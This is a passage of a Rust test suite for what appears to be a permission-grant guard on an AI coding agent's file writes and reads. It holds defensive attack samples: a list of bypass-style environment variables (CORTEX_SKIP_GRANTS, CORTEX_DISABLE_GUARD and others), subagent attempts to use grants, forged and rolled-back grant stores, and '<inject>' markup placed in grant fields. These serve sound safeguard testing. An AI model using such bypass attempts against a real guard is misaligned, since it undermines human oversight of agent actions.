    assert!(verify_privileged_human_peer(&unverified_creds, None).is_err());

    // 3. Subagent (`CORTEX_ORIGIN_TRACE_ID`) blocked from USING an active `--once` grant (0 consumed):
    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        now,
    );
    let sub_hook = run_cli_with_stdin(
        &["hook-agy", "pre-tool-use"],
        &ws,
        &home,
        &cortex_home,
        &[("CORTEX_ORIGIN_TRACE_ID", "sub-trace-hook")],
        Some(&json!({
            "cwd": ws.to_string_lossy(),
            "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "sub\n" } }
        })),
    );
    assert_eq!(serde_json::from_slice::<Value>(&sub_hook.stdout).unwrap()["decision"], "deny");

    // 4. Subagent blocked from SEEING `<active_grants>` in `PreInvocation` recall!
    let sub_recall = run_cli_with_stdin(
        &["hook-agy", "pre-invocation"],
        &ws,
        &home,
        &cortex_home,
        &[("CORTEX_ORIGIN_TRACE_ID", "sub-trace-recall")],
        Some(&json!({
            "cwd": ws.to_string_lossy(),
            "conversationId": "sess-sub-recall",
            "lastUserInput": "deploy workflow"
        })),
    );
    let recall_stdout = String::from_utf8_lossy(&sub_recall.stdout);
    assert!(!recall_stdout.contains("<active_grants>"), "TM-28 subagent must not see <active_grants>: {recall_stdout}");

    // Non-subagent still succeeds on untouched `--once` grant:
    let human_hook = run_cli_with_stdin(
        &["hook-agy", "pre-tool-use"],
        &ws,
        &home,
        &cortex_home,
        &[],
        Some(&json!({
            "cwd": ws.to_string_lossy(),
            "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "ok\n" } }
        })),
    );
    assert_eq!(serde_json::from_slice::<Value>(&human_hook.stdout).unwrap()["decision"], "allow");
}

#[test]
fn tm29_dedicated_0600_grants_key_nofollow_and_zero_tmp_fallback() {
    // 1. Both CORTEX_HOME and HOME unset -> fail closed (ZERO `/tmp/.cortex` fallback!).
    assert!(matches!(
        resolve_strict_cortex_home_with_env(None, None),
        Err(GrantStoreError::MissingCortexHome(_))
    ));

    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm29");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    // 2. Verify `0700` dir, `0600` 32-byte `grants.key` (separate from `snapshot.key`).
    let dir_mode = fs::symlink_metadata(&grants_dir).unwrap().permissions().mode() & 0o777;
    assert_eq!(dir_mode, 0o700);
    let key_path = grants_dir.join(GRANTS_KEY_FILENAME);
    let key_meta = fs::symlink_metadata(&key_path).unwrap();
    assert_eq!(key_meta.permissions().mode() & 0o777, 0o600);
    assert_eq!(key_meta.len(), 32);
    assert!(!cortex_home.join("snapshot.key").exists());

    // 3. Bad permissions (`0644` on key, `0755` on dir) fail closed:
    fs::set_permissions(&key_path, fs::Permissions::from_mode(0o644)).unwrap();
    assert!(matches!(load_verified_workspace_grants(&grants_dir, &ws_ns), Err(GrantStoreError::Tampered(_))));
    fs::set_permissions(&key_path, fs::Permissions::from_mode(0o600)).unwrap();

    fs::set_permissions(&grants_dir, fs::Permissions::from_mode(0o755)).unwrap();
    assert!(matches!(load_verified_workspace_grants(&grants_dir, &ws_ns), Err(GrantStoreError::Tampered(_))));
    fs::set_permissions(&grants_dir, fs::Permissions::from_mode(0o700)).unwrap();

    // 4. Symlinked `grants.key` rejected by `O_NOFOLLOW` (`ELOOP` -> `Tampered`):
    let key_bytes = fs::read(&key_path).unwrap();
    let decoy = home.join("decoy.key");
    fs::write(&decoy, &key_bytes).unwrap();
    fs::set_permissions(&decoy, fs::Permissions::from_mode(0o600)).unwrap();
    fs::remove_file(&key_path).unwrap();
    std::os::unix::fs::symlink(&decoy, &key_path).unwrap();
    assert!(matches!(load_verified_workspace_grants(&grants_dir, &ws_ns), Err(GrantStoreError::Tampered(_))));
}

#[test]
fn tm30_epoch_lock_and_store_mac_anti_rollback_including_epoch_deletion() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm30");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();
    let g = mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    let snap_path = workspace_snapshot_path(&grants_dir, &ws_ns);
    let epoch_path = grants_dir.join(GRANTS_EPOCH_FILENAME);
    let gen1_snap = fs::read(&snap_path).unwrap();

    // Advance store generation via revoke (gen=2):
    revoke_grants_in_store(&grants_dir, None, &ws_ns, Some(&g.grant_id), false, "human_tty", now + 5).unwrap();

    // 1. Restoring valid MAC'd gen=1 snapshot fails closed with `RollbackDetected`!
    fs::write(&snap_path, &gen1_snap).unwrap();
    assert!(matches!(
        load_verified_workspace_grants(&grants_dir, &ws_ns),
        Err(GrantStoreError::RollbackDetected(_))
    ));

    // 2. Deleting `epoch.lock` while snapshot exists ALSO fails closed with `RollbackDetected`!
    let epoch_backup = fs::read(&epoch_path).unwrap();
    fs::remove_file(&epoch_path).unwrap();
    assert!(matches!(
        load_verified_workspace_grants(&grants_dir, &ws_ns),
        Err(GrantStoreError::RollbackDetected(_))
    ));

    // 3. 1-byte tamper in `epoch.lock` fails closed with `Tampered`!
    let mut bad_epoch = epoch_backup;
    if let Some(pos) = bad_epoch.windows(4).position(|w| w == b"\"mac") {
        bad_epoch[pos + 10] ^= 0x01;
    }
    fs::write(&epoch_path, &bad_epoch).unwrap();
    assert!(matches!(
        load_verified_workspace_grants(&grants_dir, &ws_ns),
        Err(GrantStoreError::Tampered(_))
    ));
}

#[test]
fn tm31_canonical_ws_blake3_cross_workspace_bola_isolation() {
    let (_guard, home, cortex_home, grants_dir, ws_a) = fresh_env("tm31");
    let ws_b = ws_a.parent().unwrap().join("repo_b");
    fs::create_dir_all(ws_a.join(".github/workflows")).unwrap();
    fs::create_dir_all(ws_b.join(".github/workflows")).unwrap();
    fs::write(ws_a.join(".github/workflows/deploy.yml"), "name: a\n").unwrap();
    fs::write(ws_b.join(".github/workflows/deploy.yml"), "name: b\n").unwrap();
    let _ = git_init_and_commit(&ws_a);
    let _ = git_init_and_commit(&ws_b);

    let ns_a = resolve_workspace_namespace(&ws_a, None);
    let ns_b = resolve_workspace_namespace(&ws_b, None);
    assert_ne!(ns_a, ns_b);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws_a,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    // Workspace A allows; Workspace B denies!
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_a.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "name: a2\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws_b.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "name: b2\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "deny"
    );

    // Cross-workspace snapshot copy replay (copy A's valid signed file to B's filename) fails closed (`Tampered`)!
    let snap_a = workspace_snapshot_path(&grants_dir, &ns_a);
    let snap_b = workspace_snapshot_path(&grants_dir, &ns_b);
    fs::copy(&snap_a, &snap_b).unwrap();
    fs::set_permissions(&snap_b, fs::Permissions::from_mode(0o600)).unwrap();
    assert!(matches!(
        load_verified_workspace_grants(&grants_dir, &ns_b),
        Err(GrantStoreError::Tampered(_))
    ));
}

#[test]
fn tm32_local_only_non_sync_wall_grants_never_enter_cortex_nodes_or_relay() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm32");
    let events_db = cortex_home.join("events.sqlite");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    fs::write(ws.join(".env.local"), "SECRET=1\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();
    let g_2a = mint_path_grant(&grants_dir, Some(&events_db), &ws, &home, &cortex_home, ".github/workflows/deploy.yml", GrantCapability::FsWrite, false, GrantDuration::Ttl { ttl_secs: 900 }, Some(now + 900), now);
    let g_2b = mint_path_grant(&grants_dir, Some(&events_db), &ws, &home, &cortex_home, ".env.local", GrantCapability::FsRead, false, GrantDuration::Once { max_idle_secs: 600 }, Some(now + 600), now);

    // `cortex.sqlite` schema stays strictly `3.5.0-FINAL` (Migration v5) and contains 0 grant rows / 0 grant IDs in `cortex_nodes`.
    assert_eq!(CORTEX_SCHEMA_VERSION, "3.5.0-FINAL");
    let cortex_db = cortex_home.join("cortex.sqlite");
    let engine = CortexEngine::open(&cortex_db, None, None, None, 2).expect("open cortex.sqlite");
    let recall = engine
        .recall_context(&RecallRequest {
            query: &format!("{} {} deploy .env.local", g_2a.grant_id, g_2b.grant_id),
            namespace: &ws_ns,
            egress_mode: "cloud_llm",
            top_k: 16,
            token_budget: 2048,
            now_iso_opt: None,
        })
        .unwrap();
    assert!(recall.active_hits.is_empty(), "TM-32 grants must never enter cortex_nodes");
    let conn = rusqlite::Connection::open(&cortex_db).unwrap();
    let has_grants_table: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name='access_grants'",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(has_grants_table, 0, "TM-32 access_grants must NEVER be created in cortex.sqlite");

    // Relay exportable rows (`nodes` where sensitivity != 'local_only') contain ZERO grant artifacts.
    let shareable_count: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM nodes WHERE sensitivity != 'local_only'",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(shareable_count, 0, "TM-32 grants must never enter Relay shareable nodes");
}

#[test]
fn tm33_active_grants_xml_escaping_budget_cap_subagent_strip_dedup_and_compaction_epoch() {
    let nonce = generate_csprng_nonce_128().unwrap();
    let close_tag = format!("</cortex_context_{nonce}>");

    // 1. Omitted (`0` B) when empty:
    let empty = RecallEnvelopeData {
        active_nodes: vec![RecallNodeItem {
            uid: "DEC-1".into(),
            node_type: "DECISION".into(),
            title: "Rule".into(),
            body: "Keep invariant".into(),
            epistemic_status: "HUMAN_VERIFIED".into(),
            reversibility: "one_way_door".into(),
            sensitivity: "public".into(),
            omitted_clauses: 0,
            ..Default::default()
        }],
        ..RecallEnvelopeData::default()
    };
    let r_empty = render_cortex_context_xml_with_report(&nonce, &empty, 1200).unwrap();
    assert!(!r_empty.xml.contains("<active_grants>") && r_empty.rendered_grant_ids.is_empty());

    // 2. XML escaping + `<= 6` items + `<= 480` B cap + zero starvation of `<active_decisions>`:
    let many_grants: Vec<ActiveGrantItem> = (1..=10)
        .map(|i| ActiveGrantItem {
            grant_id: format!("GRT-{i:02}\"&<>'"),
            tier: "2a".into(),
            cap: "fs_write".into(),
            scope: format!(".github/workflows/job-{i}\"><inject>&.yml"),
            mode: "ttl".into(),
            expires_at: Some("2026-11-24T19:00:00Z".into()),
            status: "active".into(),
            allow_subagents: false,
        })
        .collect();
    let full = RecallEnvelopeData {
        active_nodes: empty.active_nodes.clone(),
        active_grants: many_grants,
        ..RecallEnvelopeData::default()
    };
    let r_full = render_cortex_context_xml_with_report(&nonce, &full, 1200).unwrap();
    assert_eq!(r_full.xml.matches(&close_tag).count(), 1);
    assert!(r_full.xml.contains("<active_decisions>") && r_full.xml.contains("DEC-1"));
    assert!(r_full.rendered_grant_ids.len() <= MAX_ACTIVE_GRANTS_ITEMS);
    let sec_start = r_full.xml.find("<active_grants>").unwrap();
    let sec_end = r_full.xml.find("</active_grants>\n").unwrap() + "</active_grants>\n".len();
    assert!(
        sec_end - sec_start <= MAX_ACTIVE_GRANTS_BYTES,
        "TM-33 <active_grants> section exceeded 480B cap: {}B",
        sec_end - sec_start
    );
    assert!(!r_full.xml.contains("<inject"));
    assert!(r_full.xml.contains("&amp;") && r_full.xml.contains("&quot;") && r_full.xml.contains("&apos;"));

    // 3. Online `SessionDedupCache` suppression, one-shot terminal delta, and `compaction_epoch` re-emit:
    let cache = SessionDedupCache::with_boot_secret([0x33u8; 32]);
    let k0 = compute_scoped_session_key_with_epoch("sess-33", "ws:33", "cloud_llm", None, None);
    let k1 = compute_scoped_session_key_with_epoch("sess-33", "ws:33", "cloud_llm", None, Some("epoch=1"));
    let g1 = ActiveGrantItem {
        grant_id: "GRT-33A".into(),
        tier: "2a".into(),
        cap: "fs_write".into(),
        scope: ".github/workflows/deploy.yml".into(),
        mode: "once".into(),
        expires_at: Some("2026-11-24T19:00:00Z".into()),
        status: "active".into(),
        allow_subagents: false,
    };
    let env1 = RecallEnvelopeData {
        active_grants: vec![g1.clone()],
        ..RecallEnvelopeData::default()
    };
    let seqs = HashMap::new();
    let (t1, n1, _) = cache.filter_and_record_envelope(Some(&k0), env1.clone(), &seqs);
    assert_eq!(t1.active_grants.len(), 1);
    let (t2, _, _) = cache.filter_and_record_envelope(Some(&k0), env1, &seqs);
    assert!(t2.active_grants.is_empty(), "TM-33 Turn 2 unchanged grant must suppress");
    let mut g1_done = g1.clone();
    g1_done.status = "consumed".into();
    let inactive = HashMap::from([(g1.grant_id.clone(), g1_done)]);
    let (t3, _, _) = cache.filter_envelope_scoped_with_grant_deltas(
        Some(&k0),
        RecallEnvelopeData::default(),
        &seqs,
        &inactive,
    );
    assert_eq!(t3.active_grants.len(), 1);
    assert_eq!(t3.active_grants[0].status, "consumed");
    let rep3 = render_cortex_context_xml_with_report(n1.as_deref().unwrap(), &t3, 1200).unwrap();
    cache.record_rendered_scoped(Some(&k0), &t3, &rep3, &seqs);
    let (t4, _, _) = cache.filter_envelope_scoped_with_grant_deltas(
        Some(&k0),
        RecallEnvelopeData::default(),
        &seqs,
        &inactive,
    );
    assert!(t4.active_grants.is_empty(), "TM-33 consumed delta must emit once only");
    let (t5, _, _) = cache.filter_envelope_scoped_with_grant_deltas(
        Some(&k1),
        RecallEnvelopeData { active_grants: vec![g1], ..RecallEnvelopeData::default() },
        &seqs,
        &HashMap::new(),
    );
    assert_eq!(t5.active_grants.len(), 1, "TM-33 compaction_epoch reset must re-emit live grant");

    // 4. Offline stateless fallback dedup handles empty workspace cleanly without panic:
    let (_guard, _home, _ch, _gd, ws) = fresh_env("tm33-offline");
    assert_eq!(
        build_stateless_offline_xml_fallback_deduped_with_epoch(&ws, "query", Some("s33"), None),
        StatelessFallbackOutcome::NoLocalSnapshot
    );
}

#[test]
fn tm34_zero_production_env_var_bypasses() {
    let (_guard, home, cortex_home, _grants_dir, ws) = fresh_env("tm34");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    fs::write(ws.join(".env.local"), "SECRET=1\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let bypass_envs = [
        ("CORTEX_SKIP_GRANTS", "1"),
        ("CORTEX_BYPASS_GRANTS", "true"),
        ("CORTEX_ALLOW_ALL", "1"),
        ("CORTEX_NO_TTY", "1"),
        ("CORTEX_SKIP_TTY", "1"),
        ("CORTEX_DISABLE_GUARD", "1"),
        ("CORTEX_GRANT_BYPASS", "1"),
        ("CORTEX_TEST_MODE", "1"),
    ];

    // PreToolUse MUST STILL DENY both Tier-2A and Tier-2B with all bypass env vars set!
    for target in [".github/workflows/deploy.yml", ".env.local"] {
        let out = run_cli_with_stdin(
            &["hook-agy", "pre-tool-use"],
            &ws,
            &home,
            &cortex_home,
            &bypass_envs,
            Some(&json!({
                "cwd": ws.to_string_lossy(),
                "toolCall": { "name": "write_file", "args": { "Path": target, "Content": "pwn\n" } }
            })),
        );
        assert_eq!(out.status.code(), Some(i32::from(EXIT_OK)));
        let v: Value = serde_json::from_slice(&out.stdout).unwrap();
        assert_eq!(v["decision"], "deny", "TM-34 env vars must never bypass guard for {target}");
    }

    // `cortex grant add` with all bypass env vars STILL fails closed on guardrails AND when `/dev/tty` is detached (EXIT 78)!
    let t2b_out = run_cli_with_stdin(
        &["grant", "add", "--path", ".env.local", "--mode", "read", "--once"],
        &ws,
        &home,
        &cortex_home,
        &bypass_envs,
        None,
    );
    assert_eq!(
        t2b_out.status.code(),
        Some(i32::from(POLICY_TAMPER_DETECTED)),
        "TM-34 env vars must never bypass Tier-2B guardrails"
    );

    // Run `cortex grant add --path .github/workflows/deploy.yml --mode write --once` in a new session (no `/dev/tty`)
    // so it cannot block on any parent controlling terminal, verifying `CORTEX_NO_TTY` / `CORTEX_SKIP_TTY` never bypass `/dev/tty`!
    let mut detach_cmd = Command::new("python3");
    detach_cmd
        .args([
            "-c",
            "import os, subprocess, sys; r, w = os.pipe(); pid = os.fork(); \
             (os.setsid(), os.close(r), os._exit(subprocess.call(sys.argv[1:], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))) if pid == 0 else (os.close(w), sys.exit(os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1])))",
        ])
        .arg(cortex_bin())
        .args(["grant", "add", "--path", ".github/workflows/deploy.yml", "--mode", "write", "--once"])
        .current_dir(&ws)
        .env("HOME", &home)
        .env("CORTEX_HOME", &cortex_home)
        .env_remove("CORTEX_ORIGIN_TRACE_ID");
    for (k, v) in &bypass_envs {
        detach_cmd.env(k, v);
    }
    let detached_out = detach_cmd.output().expect("run detached cortex grant add");
    assert_eq!(
        detached_out.status.code(),
        Some(i32::from(POLICY_TAMPER_DETECTED)),
        "TM-34 env vars must never bypass /dev/tty confirmation"
    );
}
